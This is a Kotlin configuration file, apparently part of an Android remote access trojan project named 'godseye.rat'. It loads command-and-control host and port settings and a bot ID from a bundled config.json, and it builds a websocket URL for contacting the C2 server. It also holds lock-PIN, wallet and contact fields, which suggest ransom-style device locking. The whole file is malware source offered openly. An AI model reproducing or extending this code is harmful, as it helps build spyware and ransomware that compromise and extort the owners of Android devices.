// language: Kotlin, file: Config.kt, target: Android (rat-apk)
package com.godseye.rat

import android.content.Context
import org.json.JSONObject

object Config {
    var c2Host: String = ""
    var c2Port: Int = 0
    var scheme: String = "ws"
    var botId: String = ""
    var genId: String = ""
    var tokenHash: String = ""
    var lockPin: String = ""
    var wallet: String = ""
    var contact: String = ""
    var maxTries: Int = 5
    var versionName: String = ""

    fun load(ctx: Context) {
        try {
            val raw = ctx.assets.open("config.json").bufferedReader().use { it.readText() }
            val j = JSONObject(raw)
            c2Host = j.optString("c2_host", "")
            c2Port = j.optInt("c2_port", 0)
            scheme = j.optString("scheme", "ws")
            botId = j.optString("bot_id", "")
            genId = j.optString("gen_id", "")
            tokenHash = j.optString("token_hash", "")
            lockPin = j.optString("lock_pin", "")
            wallet = j.optString("wallet", "")
            contact = j.optString("contact", "")
            maxTries = j.optInt("max_tries", 5)
            versionName = j.optString("version_name", "")
        } catch (_: Throwable) {}
    }

    fun ready(): Boolean = c2Host.isNotBlank() && c2Port > 0 && botId.isNotBlank()

    fun wsUrl(): String = "$scheme://$c2Host:$c2Port/ws?bot=$botId"
}